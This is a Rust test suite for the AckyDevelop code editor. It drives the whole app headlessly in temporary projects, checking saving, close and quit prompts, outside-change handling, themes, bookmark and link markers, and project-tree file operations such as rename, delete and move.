//! Whole-app tests (#5): drive `AckyDevelop::frame` headlessly with real
//! input events, and press buttons in prompts through the accessibility
//! tree, the way VoiceOver would. Each test works in its own temporary
//! project and never touches the user's settings or recent projects.

use std::fs;
use std::path::PathBuf;

use egui::{
    Event, Key, Modifiers, RawInput, Rect, ViewportCommand, ViewportEvent, ViewportId, accesskit,
    pos2, vec2,
};

use super::*;
use crate::bookmarks::Kind;
use crate::panels::editor::External;

#[path = "mcp_tests.rs"]
mod mcp;

#[path = "float_tests.rs"]
mod floating;

struct Harness {
    ctx: egui::Context,
    app: AckyDevelop,
    dir: PathBuf,
    time: f64,
    /// The accessibility tree from the last frame.
    nodes: Vec<(accesskit::NodeId, accesskit::Node)>,
    /// Window commands the app sent in the last frame.
    commands: Vec<ViewportCommand>,
    /// Text copied to the clipboard, ever.
    copied: Vec<String>,
}

impl Drop for Harness {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.dir);
    }
}

impl Harness {
    /// A project with `main.go`, opened, with `main.go` in a tab.
    fn new(name: &str) -> Self {
        Self::with_files(name, &[])
    }

    /// Like `new`, with extra project files (relative path, contents).
    fn with_files(name: &str, files: &[(&str, &str)]) -> Self {
        let dir = std::env::temp_dir().join(format!("acky-app-{}-{name}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("main.go"), "package main\n").unwrap();
        for (path, text) in files {
            let path = dir.join(path);
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(path, text).unwrap();
        }
        let dir = dir.canonicalize().unwrap();

        let ctx = egui::Context::default();
        ctx.enable_accesskit();
        // gopls only where a test asks for it (it's a real process).
        let mut settings = Settings::default();
        settings.languages.use_gopls = false;
        let app = AckyDevelop::for_tests(&ctx, settings);
        let mut h = Self {
            ctx,
            app,
            dir,
            time: 0.0,
            nodes: Vec::new(),
            commands: Vec::new(),
            copied: Vec::new(),
        };
        let dir = h.dir.clone();
        h.app.reopen(&h.ctx.clone(), dir.clone());
        h.ws().editor.open(&dir.join("main.go"));
        h.frame(vec![]);
        h.frame(vec![]);
        h
    }

    fn ws(&mut self) -> &mut Workspace {
        match &mut self.app.win.screen {
            Screen::Workspace(ws) => ws,
            Screen::Welcome(_) => panic!("expected a workspace"),
        }
    }

    fn file(&self) -> String {
        fs::read_to_string(self.dir.join("main.go")).unwrap()
    }

    fn doc_text(&mut self) -> String {
        self.ws().editor.active_doc().unwrap().text.clone()
    }

    fn run(&mut self, events: Vec<Event>, close_requested: bool) {
        self.time += 0.1;
        let mut input = RawInput {
            screen_rect: Some(Rect::from_min_size(pos2(0., 0.), vec2(1200., 800.))),
            time: Some(self.time),
            events,
            ..Default::default()
        };
        let root = input.viewports.entry(ViewportId::ROOT).or_default();
        root.focused = Some(floating::focused().is_none());
        if close_requested {
            root.events.push(ViewportEvent::Close);
        }
        let app = &mut self.app;
        floating::before_frame(self.time);
        let out = self.ctx.run_ui(input, |ui| app.frame(ui));
        floating::after_frame(&out);
        self.nodes = out
            .platform_output
            .accesskit_update
            .as_ref()
            .map(|u| u.nodes.clone())
            .unwrap_or_default();
        for command in &out.platform_output.commands {
            if let egui::OutputCommand::CopyText(text) = command {
                self.copied.push(text.clone());
            }
        }
        self.commands = out
            .viewport_output
            .get(&ViewportId::ROOT)
            .map(|v| v.commands.clone())
            .unwrap_or_default();
        out.drop_without_applying_deltas();
    }

    fn frame(&mut self, events: Vec<Event>) {
        self.run(events, false);
    }

    /// Let time pass so the disk check runs.
    fn wait(&mut self, seconds: f64) {
        self.time += seconds;
        self.frame(vec![]);
        self.frame(vec![]);
    }

    fn type_text(&mut self, text: &str) {
        self.frame(vec![Event::Text(text.into())]);
    }

    /// Type a line and press Enter (Enter is a key, not text).
    fn type_line(&mut self, text: &str) {
        self.type_text(text);
        self.frame(vec![Event::Key {
            key: Key::Enter,
            physical_key: None,
            pressed: true,
            repeat: false,
            modifiers: Modifiers::NONE,
        }]);
    }

    fn shortcut(&mut self, key: Key) {
        self.frame(vec![Event::Key {
            key,
            physical_key: None,
            pressed: true,
            repeat: false,
            modifiers: Modifiers::COMMAND,
        }]);
    }

    /// Run frames until the bookmark scanner has delivered (it runs on a
    /// background thread).
    fn wait_for_scan(&mut self, entries: usize) {
        for _ in 0..300 {
            self.frame(vec![]);
            let ws = self.ws();
            let n = [Kind::Bookmark, Kind::Todo, Kind::Link]
                .iter()
                .map(|k| ws.bookmarks.index.entries(*k).len())
                .sum::<usize>();
            if ws.bookmarks.index.ready && n >= entries {
                self.frame(vec![]);
                return;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        panic!("scan didn't finish");
    }

    /// A prompt is laid out invisibly on its first frame; give it one more.
    fn settle(&mut self) {
        self.frame(vec![]);
    }

    fn is_disabled(&self, id: accesskit::NodeId) -> bool {
        self.nodes.iter().any(|(i, n)| *i == id && n.is_disabled())
    }

    /// How far down the button labelled `label` is.
    fn button_y(&self, label: &str) -> f64 {
        let id = self
            .button(label)
            .unwrap_or_else(|| panic!("{label} on screen"));
        let node = &self.nodes.iter().find(|(i, _)| *i == id).unwrap().1;
        node.bounds().unwrap().y0
    }

    fn has_button(&self, label: &str) -> bool {
        self.button(label).is_some()
    }

    fn button(&self, label: &str) -> Option<accesskit::NodeId> {
        self.nodes
            .iter()
            .find(|(_, n)| {
                n.role() == accesskit::Role::Button
                    && (n.label() == Some(label) || n.value() == Some(label))
            })
            .map(|(id, _)| *id)
    }

    /// Press a button by its label, as a screen reader would.
    fn click(&mut self, label: &str) {
        let node = self
            .button(label)
            .unwrap_or_else(|| panic!("no “{label}” button on screen"));
        self.frame(vec![Event::AccessKitActionRequest(
            accesskit::ActionRequest {
                action: accesskit::Action::Click,
                target_tree: accesskit::TreeId::ROOT,
                target_node: node,
                data: None,
            },
        )]);
        self.frame(vec![]);
    }
}

// ---- typing and saving -------------------------------------------------

#[test]
fn typing_and_saving() {
    let mut h = Harness::new("type-save");
    h.type_text("// hi");
    assert!(h.doc_text().starts_with("// hi"));
    assert!(h.ws().editor.any_dirty());
    assert_eq!(h.ws().editor.active_doc().unwrap().cursor, (1, 6));
    h.shortcut(Key::S);
    assert_eq!(h.file(), "// hipackage main\n");
    assert!(!h.ws().editor.any_dirty());
}

// ---- closing a tab -----------------------------------------------------

#[test]
fn closing_an_edited_tab_asks_and_cancel_keeps_it() {
    let mut h = Harness::new("close-cancel");
    h.type_text("x");
    h.shortcut(Key::W);
    h.settle();
    assert!(h.has_button("Don’t Save"));
    h.click("Cancel");
    assert_eq!(h.ws().editor.docs.len(), 1);
    assert!(h.doc_text().starts_with('x'));
}

#[test]
fn closing_without_saving_leaves_the_file_alone() {
    let mut h = Harness::new("close-discard");
    h.type_text("x");
    h.shortcut(Key::W);
    h.settle();
    h.click("Don’t Save");
    assert!(h.ws().editor.docs.is_empty());
    assert_eq!(h.file(), "package main\n");
}

#[test]
fn closing_with_save_writes_then_closes() {
    let mut h = Harness::new("close-save");
    h.type_text("x");
    h.shortcut(Key::W);
    h.settle();
    h.click("Save");
    assert!(h.ws().editor.docs.is_empty());
    assert_eq!(h.file(), "xpackage main\n");
}

// ---- quitting and leaving the project ----------------------------------

#[test]
fn quitting_with_unsaved_changes_asks_and_save_all_quits() {
    let mut h = Harness::new("quit-save");
    h.type_text("x");
    h.menu(Cmd::Quit);
    h.frame(vec![]);
    assert!(h.has_button("Save All"));
    h.click("Save All");
    assert_eq!(h.file(), "xpackage main\n");
    // The close went out in the click's frame or the one after.
    assert!(h.app.allow_close);
}

#[test]
fn quitting_without_saving_quits_and_leaves_the_file() {
    let mut h = Harness::new("quit-discard");
    h.type_text("x");
    h.menu(Cmd::Quit);
    h.frame(vec![]);
    h.click("Don’t Save");
    assert!(h.app.allow_close);
    assert_eq!(h.file(), "package main\n");
}

#[test]
fn quitting_with_nothing_unsaved_just_quits() {
    let mut h = Harness::new("quit-clean");
    h.menu(Cmd::Quit);
    assert!(h.app.allow_close);
    assert!(h.commands.contains(&ViewportCommand::Close));
}

#[test]
fn the_red_button_with_unsaved_changes_asks_before_closing_the_window() {
    let mut h = Harness::new("close-window-ask");
    h.type_text("x");
    h.run(vec![], true);
    assert!(h.commands.contains(&ViewportCommand::CancelClose));
    h.frame(vec![]);
    assert!(h.has_label_text("Save changes before closing the window?"));
    h.click("Cancel");
    h.frame(vec![]);
    assert!(h.app.root_open, "still open");
    assert!(!h.app.allow_close);
}

#[test]
fn closing_the_project_with_unsaved_changes_asks_first() {
    let mut h = Harness::new("close-project");
    h.type_text("x");
    h.app.handle(&h.ctx.clone(), Action::CloseProject);
    h.frame(vec![]);
    h.settle();
    assert!(
        matches!(h.app.win.screen, Screen::Workspace(_)),
        "still open"
    );
    h.click("Cancel");
    assert!(matches!(h.app.win.screen, Screen::Workspace(_)));
    h.app.handle(&h.ctx.clone(), Action::CloseProject);
    h.frame(vec![]);
    h.settle();
    h.click("Don’t Save");
    assert!(matches!(h.app.win.screen, Screen::Welcome(_)));
    assert_eq!(h.file(), "package main\n");
}

// ---- files changed on disk (#1) in both editors -------------------------

#[test]
fn outside_change_reloads_clean_tab() {
    let mut h = Harness::new("reload");
    fs::write(h.dir.join("main.go"), "package main // from git\n").unwrap();
    h.wait(3.0);
    assert_eq!(h.doc_text(), "package main // from git\n");
    assert!(!h.ws().editor.any_dirty());
    // The editor itself shows the new text, so typing continues from it.
    h.type_text("Z");
    assert!(h.doc_text().contains("// from git"));
}

#[test]
fn outside_change_with_edits_shows_bar_and_keep_mine_saves() {
    let mut h = Harness::new("keep-mine");
    h.type_text("mine ");
    fs::write(h.dir.join("main.go"), "package main // gofmt\n").unwrap();
    h.wait(3.0);
    assert_eq!(
        h.ws().editor.active_doc().unwrap().external,
        Some(External::Changed)
    );
    h.click("Keep Mine");
    h.shortcut(Key::S);
    assert_eq!(h.file(), "mine package main\n");
}

#[test]
fn saving_over_an_outside_change_asks_and_overwrite_writes() {
    let mut h = Harness::new("overwrite");
    h.type_text("mine ");
    fs::write(h.dir.join("main.go"), "package main // newer, longer\n").unwrap();
    h.shortcut(Key::S); // before the periodic check notices
    assert_eq!(
        h.file(),
        "package main // newer, longer\n",
        "not overwritten"
    );
    h.frame(vec![]);
    h.click("Overwrite");
    assert_eq!(h.file(), "mine package main\n");
}

// ---- settings ------------------------------------------------------------

#[test]
fn settings_open_with_command_comma_and_close_with_escape() {
    let mut h = Harness::new("settings");
    h.shortcut(Key::Comma);
    h.frame(vec![]);
    assert!(h.app.settings_ui.open);
    h.frame(vec![Event::Key {
        key: Key::Escape,
        physical_key: None,
        pressed: true,
        repeat: false,
        modifiers: Modifiers::NONE,
    }]);
    assert!(!h.app.settings_ui.open);
}

#[test]
fn settings_changes_apply_live() {
    let mut h = Harness::new("settings-live");
    h.app.settings.theme_mut().palette.background = egui::Color32::from_rgb(10, 20, 30);
    h.frame(vec![]);
    assert_eq!(theme::c().island_bg, egui::Color32::from_rgb(10, 20, 30));
    h.app.settings.theme_mut().palette = Default::default();
    h.frame(vec![]);
}

#[test]
fn themes_switch_save_and_reload_from_settings_toml() {
    let mut h = Harness::new("themes");
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("settings.toml");
    h.app.settings_file = Some(file.clone());
    let spacing = |h: &Harness| h.ctx.global_style().spacing.item_spacing;

    // A copy of Default with wider spacing applies live and is saved.
    h.app.settings.duplicate_theme();
    h.app.settings.theme_mut().item_spacing = [10.0, 7.0];
    h.frame(vec![]);
    assert_eq!(spacing(&h), egui::vec2(10.0, 7.0));
    let text = fs::read_to_string(&file).unwrap();
    assert!(text.contains("[themes.\"Default copy\"]"), "{text}");
    assert!(text.contains("[themes.Default]"), "{text}");
    // Back to Default: unchanged.
    h.app.settings.appearance.theme = "Default".into();
    h.frame(vec![]);
    assert_eq!(spacing(&h), egui::vec2(6.0, 4.0));

    // Edited by hand, then Reload in Settings.
    fs::write(
        &file,
        "[appearance]\ntheme = \"Night\"\n[themes.Night]\nitem_spacing = [3.0, 2.0]\n",
    )
    .unwrap();
    h.app
        .settings_ui
        .requests
        .push(settings_window::Request::Reload);
    h.frame(vec![]);
    assert_eq!(h.app.settings.appearance.theme, "Night");
    assert_eq!(spacing(&h), egui::vec2(3.0, 2.0));
    assert!(h.app.settings.themes.contains_key("Default"));

    // Saved from anywhere else: read back without asking. A bad colour
    // is reported and the rest still applies.
    fs::write(
        &file,
        "[appearance]\ntheme = \"Night\"\n[themes.Night]\nitem_spacing = [5.0, 2.0]\n\
         [themes.Night.palette]\ntext = \"pink\"\n",
    )
    .unwrap();
    h.app.settings_stamp = None;
    h.app.settings_checked = None;
    h.frame(vec![]);
    assert_eq!(spacing(&h), egui::vec2(5.0, 2.0));
    assert_eq!(h.app.settings.problems.len(), 1);
    let toast = h.last_notice().expect("a toast about the problem");
    assert!(
        toast.body.contains("themes.Night.palette.text"),
        "{toast:?}"
    );
}

// ---- bookmarks, TODOs and links (#21) -----------------------------------

const HANDLER: &str = "package orders\n\n\
// BOOKMARK: Order submission\n\
func Submit() {\n\
\t// TODO: Validate totals, Check tax, discounts and rounding\n\
}\n\
// LINK: templates/orders.gohtml\n\
// LINK: missing/nowhere.html\n";

fn bookmarks_project(name: &str) -> Harness {
    let mut h = Harness::with_files(
        name,
        &[
            ("internal/orders/handler.go", HANDLER),
            ("templates/orders.gohtml", "<div>orders</div>\n"),
        ],
    );
    h.shortcut(Key::Num2);
    assert_eq!(h.ws().layout.side, Some(SideTool::Bookmarks));
    h.wait_for_scan(4);
    h
}

#[test]
fn bookmarks_pane_lists_markers_from_closed_files() {
    let mut h = bookmarks_project("bm-list");
    let ws = h.ws();
    let marks = ws.bookmarks.index.entries(Kind::Bookmark);
    assert_eq!(marks[0].name, "Order submission");
    assert_eq!(marks[0].line, 2);
    let todos = ws.bookmarks.index.entries(Kind::Todo);
    assert_eq!(
        todos[0].description.as_deref(),
        Some("Check tax, discounts and rounding")
    );
    assert_eq!(ws.bookmarks.index.entries(Kind::Link).len(), 2);
    // Rows are on screen and reachable by screen readers.
    assert!(h.has_button("Bookmark Order submission, internal/orders/handler.go:3"));
    assert!(h.has_button("TODO Validate totals, internal/orders/handler.go:5"));
    // .acky was created with its index.
    assert!(h.dir.join(".acky/cache/bookmarks.toml").is_file());
}

#[test]
fn clicking_a_bookmark_opens_the_file_at_its_line() {
    let mut h = bookmarks_project("bm-click");
    h.click("TODO Validate totals, internal/orders/handler.go:5");
    let doc = h.ws().editor.active_doc().unwrap();
    assert!(
        doc.path
            .as_ref()
            .unwrap()
            .ends_with("internal/orders/handler.go")
    );
    assert_eq!(doc.cursor, (5, 1));
}

#[test]
fn clicking_reuses_the_tab_and_keeps_unsaved_edits() {
    let mut h = bookmarks_project("bm-reuse");
    h.click("Bookmark Order submission, internal/orders/handler.go:3");
    h.type_line("// edited");
    h.frame(vec![]); // the pane reflects edits from the previous frame
    let tabs = h.ws().editor.docs.len();
    h.click("Bookmark Order submission, internal/orders/handler.go:4");
    assert_eq!(h.ws().editor.docs.len(), tabs, "same tab");
    assert!(h.doc_text().contains("// edited"), "unsaved edit kept");
    assert_eq!(h.ws().editor.active_doc().unwrap().cursor.0, 4);
}

#[test]
fn unsaved_edits_update_the_pane_straight_away() {
    let mut h = bookmarks_project("bm-live");
    h.ws().editor.docs.clear();
    h.click("Bookmark Order submission, internal/orders/handler.go:3");
    h.type_line("// BOOKMARK: Brand new");
    h.frame(vec![]);
    let names: Vec<String> = h
        .ws()
        .bookmarks
        .index
        .entries(Kind::Bookmark)
        .iter()
        .map(|m| m.name.clone())
        .collect();
    assert!(names.contains(&"Brand new".to_owned()), "{names:?}");
    assert_eq!(names.len(), 2, "no duplicates");
}

#[test]
fn links_open_their_target_or_explain_why_not() {
    let mut h = bookmarks_project("bm-links");
    h.click("Link templates/orders.gohtml, internal/orders/handler.go:7");
    assert!(
        h.ws()
            .editor
            .active_path()
            .unwrap()
            .ends_with("templates/orders.gohtml")
    );
    let before = h.ws().editor.docs.len();
    h.click("Link missing/nowhere.html, internal/orders/handler.go:8");
    assert_eq!(h.ws().editor.docs.len(), before, "editor untouched");
    assert!(
        h.ws()
            .editor
            .error
            .as_deref()
            .unwrap()
            .contains("missing/nowhere.html")
    );
}

impl Harness {
    /// The middle of character `column` of the row of code starting `row`.
    fn in_code(&self, row: &str, column: f64) -> egui::Pos2 {
        let (b, cw) = self.text_run(row).unwrap_or_else(|| panic!("no {row}"));
        egui::pos2(
            (b.x0 + (column + 0.5) * cw) as f32,
            ((b.y0 + b.y1) / 2.0) as f32,
        )
    }

    fn shown_file(&mut self) -> String {
        let path = self.ws().editor.active_path().expect("a file").to_owned();
        path.file_name().unwrap().to_string_lossy().into_owned()
    }

    /// Open the handler the link tests use, with the pane closed.
    fn open_handler(&mut self) {
        let path = self.dir.join("internal/orders/handler.go");
        self.ws().editor.open(&path);
        self.settle();
    }
}

const LEFT: egui::PointerButton = egui::PointerButton::Primary;

#[test]
fn a_link_in_a_comment_opens_like_its_row_in_the_pane() {
    let mut h = bookmarks_project("link-click");
    // Opened already, and edited.
    let orders = h.dir.join("templates/orders.gohtml");
    h.ws().editor.open(&orders);
    h.settle();
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h.type_line("<!-- mine -->");
    h.open_handler();
    let tabs = h.ws().editor.docs.len();
    // `LINK:` itself is ordinary text; so is the space after the line.
    for column in [4.0, 40.0] {
        let pos = h.in_code("// LINK: templates", column);
        h.mouse(pos, LEFT, 1);
        assert_eq!(h.shown_file(), "handler.go", "{column}");
    }
    let link = h.in_code("// LINK: templates", 12.0);
    // A drag across it selects.
    h.frame(vec![Event::PointerMoved(link)]);
    let end = link + egui::vec2(60.0, 0.0);
    for (pos, pressed) in [(link, true), (end, false)] {
        h.frame(vec![Event::PointerMoved(pos)]);
        h.frame(vec![Event::PointerButton {
            pos,
            button: LEFT,
            pressed,
            modifiers: Modifiers::NONE,
        }]);
    }
    h.frame(vec![]);
    assert_eq!(h.shown_file(), "handler.go");
    assert!(
        !h.doc_named("internal/orders/handler.go")
            .selection()
            .is_empty()
    );
    h.wait(1.0); // not a double click
    h.mouse(link, LEFT, 1);
    assert_eq!(h.shown_file(), "orders.gohtml");
    assert_eq!(h.ws().editor.docs.len(), tabs, "the same tab");
    assert!(h.doc_text().contains("<!-- mine -->"), "edits kept");

    // One that leads nowhere says what the pane says.
    h.open_handler();
    h.click("Link missing/nowhere.html, internal/orders/handler.go:8");
    let said = h.ws().editor.error.take().expect("an error");
    h.wait(1.0);
    let missing = h.in_code("// LINK: missing", 12.0);
    h.mouse(missing, LEFT, 1);
    assert_eq!(h.ws().editor.error.take(), Some(said));
    assert_eq!(h.shown_file(), "handler.go");
}

#[test]
fn links_follow_unsaved_edits_and_leave_strings_alone() {
    let mut h = bookmarks_project("link-edits");
    h.open_handler();
    h.doc_named("internal/orders/handler.go").go_to_line(1);
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h.type_line("/* LINK: ../../templates/orders.gohtml */");
    h.type_line("var s = `");
    h.type_line("// LINK: templates/orders.gohtml");
    h.type_line("`");
    h.settle();
    let string = h.in_code("// LINK: templates/orders.gohtml", 12.0);
    h.mouse(string, LEFT, 1);
    assert_eq!(h.shown_file(), "handler.go", "an example in a string");
    h.wait(1.0);
    let edited = h.in_code("/* LINK: ../../", 14.0);
    h.mouse(edited, LEFT, 1);
    assert_eq!(h.shown_file(), "orders.gohtml");
}

#[test]
fn every_row_of_a_wrapped_link_opens_it() {
    let long = format!("{}/end.txt", ["a-long-folder-name"; 12].join("/"));
    let mut h = Harness::with_files(
        "link-wrapped",
        &[(&long, "here\n"), ("a.yaml", &format!("# LINK: {long}\n"))],
    );
    h.app.settings.editor.wrap_lines = true;
    for at_end in [false, true] {
        let path = h.dir.join("a.yaml");
        h.ws().editor.open(&path);
        h.settle();
        h.wait(1.0);
        let rows: Vec<String> = h
            .nodes
            .iter()
            .filter(|(_, n)| n.role() == accesskit::Role::TextRun)
            .filter_map(|(_, n)| n.value().map(str::to_owned))
            .filter(|v| v.contains("folder"))
            .collect();
        assert!(rows.len() > 1, "wrapped: {rows:?}");
        let row = if at_end { rows.last() } else { rows.first() }.unwrap();
        let pos = h.in_code(row, 10.0);
        h.mouse(pos, LEFT, 1);
        assert_eq!(h.shown_file(), "end.txt", "{row}");
    }
}

#[test]
fn removed_markers_disappear_after_a_rescan() {
    let mut h = bookmarks_project("bm-remove");
    h.ws().editor.docs.clear();
    fs::write(h.dir.join("internal/orders/handler.go"), "package orders\n").unwrap();
    for _ in 0..300 {
        h.wait(3.0);
        if h.ws().bookmarks.index.entries(Kind::Bookmark).is_empty() {
            return;
        }
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
    panic!("bookmark still listed");
}

#[test]
fn switching_projects_starts_with_fresh_entries() {
    let mut h = bookmarks_project("bm-switch");
    let other = std::env::temp_dir().join(format!("acky-app-{}-bm-other", std::process::id()));
    let _ = fs::remove_dir_all(&other);
    fs::create_dir_all(&other).unwrap();
    h.ws().editor.docs.clear();
    h.app.reopen(&h.ctx.clone(), other.clone());
    h.frame(vec![]);
    assert!(h.ws().bookmarks.index.entries(Kind::Bookmark).is_empty());
    let _ = fs::remove_dir_all(&other);
}

// ---- rounded corners (#31) ----------------------------------------------

#[test]
fn behind_the_rounded_corners_is_the_chrome_colour() {
    use eframe::App;
    let h = Harness::new("corners");
    let clear = h.app.clear_color(&egui::Visuals::dark());
    assert_eq!(clear, theme::c().window_bg.to_normalized_gamma_f32());
    assert_ne!(
        theme::c().window_bg,
        egui::Color32::from_rgb(12, 12, 12),
        "not eframe's near-black default"
    );
}

#[test]
fn every_side_panel_has_the_editors_background() {
    let editor = theme::content().fill;
    for tool in SideTool::ALL {
        assert_eq!(side_panel_frame(tool).fill, editor, "{tool:?}");
    }
}

// ---- Project tree file operations (#32) ---------------------------------

impl Harness {
    fn tree_menu(&mut self, name: &str) {
        self.settle();
        let id = self
            .button(name)
            .unwrap_or_else(|| panic!("missing row {name}"));
        let bounds = self
            .nodes
            .iter()
            .find(|(n, _)| *n == id)
            .unwrap()
            .1
            .bounds()
            .unwrap();
        let pos = pos2(
            bounds.x0 as f32 + 60.,
            ((bounds.y0 + bounds.y1) / 2.) as f32,
        );
        for pressed in [true, false] {
            self.frame(vec![
                Event::PointerMoved(pos),
                Event::PointerButton {
                    pos,
                    button: egui::PointerButton::Secondary,
                    pressed,
                    modifiers: Modifiers::NONE,
                },
            ]);
        }
        self.settle();
        assert!(self.has_button("Open"), "missing Project menu for {name}");
    }

    fn key(&mut self, key: Key) {
        self.frame(vec![Event::Key {
            key,
            physical_key: None,
            pressed: true,
            repeat: false,
            modifiers: Modifiers::NONE,
        }]);
    }
}

#[test]
fn project_rename_preserves_dirty_tab_and_bookmark() {
    let mut h = Harness::new("project-rename");
    h.type_line("// BOOKMARK: Changed");
    let before = h.doc_text();
    h.tree_menu("main.go");
    h.click("Rename… F2");
    h.type_line("notes.md");
    h.settle();
    assert!(h.dir.join("notes.md").exists());
    assert!(!h.dir.join("main.go").exists());
    assert_eq!(h.doc_text(), before);
    let doc = h.ws().editor.active_doc().unwrap();
    assert_eq!(doc.lang.name(), "Markdown");
    assert!(doc.is_dirty());
    let expected = h.dir.join("notes.md");
    assert_eq!(
        h.ws().bookmarks.index.entries(Kind::Bookmark)[0].path,
        expected
    );
    h.type_text("more");
    assert!(h.doc_text().contains("more"));
    h.shortcut(Key::S);
    assert_eq!(fs::read_to_string(expected).unwrap(), h.doc_text());
}

#[test]
fn project_folder_menu_creates_a_plain_file() {
    let mut h = Harness::with_files("project-new-plain", &[("notes/keep.md", "# keep\n")]);
    h.tree_menu("notes");
    h.click("New");
    h.click("Plain File");
    h.type_line("todo.txt");
    h.settle();
    assert!(h.dir.join("notes/todo.txt").exists(), "made");
    assert_eq!(h.ws().editor.active_doc().unwrap().title(), "todo.txt");
}

#[test]
fn project_folder_menu_creates_a_yaml_file() {
    let mut h = Harness::with_files("project-new-yaml", &[("deploy/keep.md", "# keep\n")]);
    h.tree_menu("deploy");
    h.click("New");
    h.click("YAML");
    h.shortcut(Key::A);
    h.type_line("staging");
    h.settle();
    assert!(h.dir.join("deploy/staging.yml").is_file());
    let doc = h.ws().editor.active_doc().unwrap();
    assert_eq!(doc.title(), "staging.yml");
    assert_eq!(doc.lang, crate::highlight::Lang::Yaml);
}

#[test]
fn project_folder_menu_creates_go_file_and_rejects_bad_names() {
    let mut h = Harness::with_files("project-new", &[("internal/orders/existing.go", "safe")]);
    h.click("internal");
    h.tree_menu("orders");
    h.click("New");
    h.click("Go File");
    h.type_line("../bad");
    assert!(!h.dir.join("internal/bad.go").exists());
    h.shortcut(Key::A);
    h.type_line("existing.go");
    assert_eq!(
        fs::read_to_string(h.dir.join("internal/orders/existing.go")).unwrap(),
        "safe"
    );
    h.settle();
    h.type_line("invoice");
    h.settle();
    assert_eq!(h.doc_text(), "package orders\n");
    assert_eq!(h.ws().editor.active_doc().unwrap().title(), "invoice.go");
    assert!(h.has_button("invoice.go"));
}

#[test]
fn project_delete_requires_confirmation_and_save_recreates() {
    let mut h = Harness::new("project-delete");
    h.type_line("// BOOKMARK: Changed");
    let before = h.doc_text();
    h.tree_menu("main.go");
    h.click("Delete Permanently…");
    h.click("Cancel");
    assert!(h.dir.join("main.go").exists());
    h.tree_menu("main.go");
    h.click("Delete Permanently…");
    h.click("Delete Permanently");
    assert!(!h.dir.join("main.go").exists());
    assert_eq!(h.doc_text(), before);
    assert_eq!(
        h.ws().editor.active_doc().unwrap().external,
        Some(External::Deleted)
    );
    assert!(h.ws().bookmarks.index.entries(Kind::Bookmark).is_empty());
    h.shortcut(Key::S);
    assert_eq!(h.file(), before);
}

#[test]
fn deleting_an_open_file_here_is_not_called_outside() {
    let mut h = Harness::with_files(
        "project-delete-log",
        &[("standard-delete-log.yml", "name: shop\n")],
    );
    let path = h.dir.join("standard-delete-log.yml");
    h.ws().editor.open(&path);
    h.frame(vec![]);
    h.tree_menu("standard-delete-log.yml");
    h.click("Delete Permanently…");
    h.click("Delete Permanently");
    assert!(!path.exists());
    // A later disk check (on focus, or every two seconds) is quiet too.
    h.ws().editor.check_disk();
    let lines: Vec<String> = crate::activity::newest_first()
        .into_iter()
        .map(|e| e.text)
        .filter(|t| t.contains("standard-delete-log.yml"))
        .collect();
    assert_eq!(lines, ["Deleted standard-delete-log.yml"], "{lines:?}");
    // The tab stays, saying so: ⌘S puts it back.
    assert_eq!(
        h.ws().editor.active_doc().unwrap().external,
        Some(External::Deleted)
    );
}

#[test]
fn project_copy_and_cut_handle_name_collisions() {
    let mut h = Harness::with_files("project-copy", &[("dest/main.go", "existing")]);
    h.tree_menu("main.go");
    h.click("Copy");
    h.tree_menu("main.go");
    h.click("Paste");
    assert_eq!(
        fs::read_to_string(h.dir.join("main copy.go")).unwrap(),
        h.file()
    );
    h.tree_menu("main.go");
    h.click("Cut");
    h.tree_menu("dest");
    h.click("Paste");
    assert!(h.dir.join("main.go").exists());
    h.key(Key::Enter);
    h.settle();
    assert_eq!(
        fs::read_to_string(h.dir.join("dest/main.go")).unwrap(),
        "existing"
    );
    assert!(h.dir.join("dest/main copy.go").exists());
    assert!(!h.dir.join("main.go").exists());
    let moved = h.dir.join("dest/main copy.go");
    assert_eq!(h.ws().editor.active_path(), Some(moved.as_path()));
}

#[test]
fn project_row_shortcuts_and_escape_leave_editor_text_alone() {
    let mut h = Harness::new("project-keys");
    let saved = h.file();
    h.click("main.go");
    h.key(Key::F2);
    h.settle();
    h.type_text("cancel.go");
    h.key(Key::Escape);
    h.settle();
    assert_eq!(h.file(), saved);
    assert_eq!(h.doc_text(), saved);
    h.click("main.go");
    h.frame(vec![Event::Key {
        key: Key::F6,
        physical_key: None,
        pressed: true,
        repeat: false,
        modifiers: Modifiers::SHIFT,
    }]);
    h.settle();
    h.type_line("renamed.go");
    h.settle();
    assert!(h.dir.join("renamed.go").is_file());
    assert_eq!(h.doc_text(), saved);
    h.click("renamed.go");
    h.type_text("hello");
    assert!(h.doc_text().contains("hello"));
}

#[test]
fn project_folder_move_updates_descendants_and_preserves_external_conflict() {
    use crate::file_ops::Operation;
    let mut h = Harness::with_files(
        "project-move",
        &[
            ("src/a.go", "package src\n"),
            ("src/nested/b.go", "// BOOKMARK: B\n"),
        ],
    );
    h.wait_for_scan(1);
    let from = h.dir.join("src");
    let to = h.dir.join("dst");
    h.ws().editor.open(&from.join("a.go"));
    h.ws().editor.focus_active();
    h.settle();
    h.type_text("edited");
    let before = h.doc_text();
    assert!(before.contains("edited"));
    fs::write(from.join("a.go"), "external changes").unwrap();
    h.ws()
        .apply_file_operation(&Operation::Move(from, to.clone()))
        .unwrap();
    assert_eq!(h.doc_text(), before);
    let doc = h.ws().editor.active_doc().unwrap();
    assert_eq!(doc.path.as_ref().unwrap(), &to.join("a.go"));
    assert_eq!(doc.external, Some(External::Changed));
    assert_eq!(
        h.ws().bookmarks.index.entries(Kind::Bookmark)[0].path,
        to.join("nested/b.go")
    );
    h.ws().editor.save_active();
    assert!(h.ws().editor.conflict.is_some());
    assert_eq!(
        fs::read_to_string(to.join("a.go")).unwrap(),
        "external changes"
    );
}

#[test]
fn project_deleted_folder_can_be_restored_by_saving_open_file() {
    let mut h = Harness::with_files(
        "project-restore",
        &[("source/sub/main.go", "package sub\n")],
    );
    let path = h.dir.join("source/sub/main.go");
    h.ws().editor.open(&path);
    h.tree_menu("source");
    h.click("Delete Permanently…");
    h.click("Delete Permanently");
    assert!(!path.exists());
    assert_eq!(
        h.ws().editor.active_doc().unwrap().external,
        Some(External::Deleted)
    );
    h.shortcut(Key::S);
    assert_eq!(fs::read_to_string(path).unwrap(), "package sub\n");
}

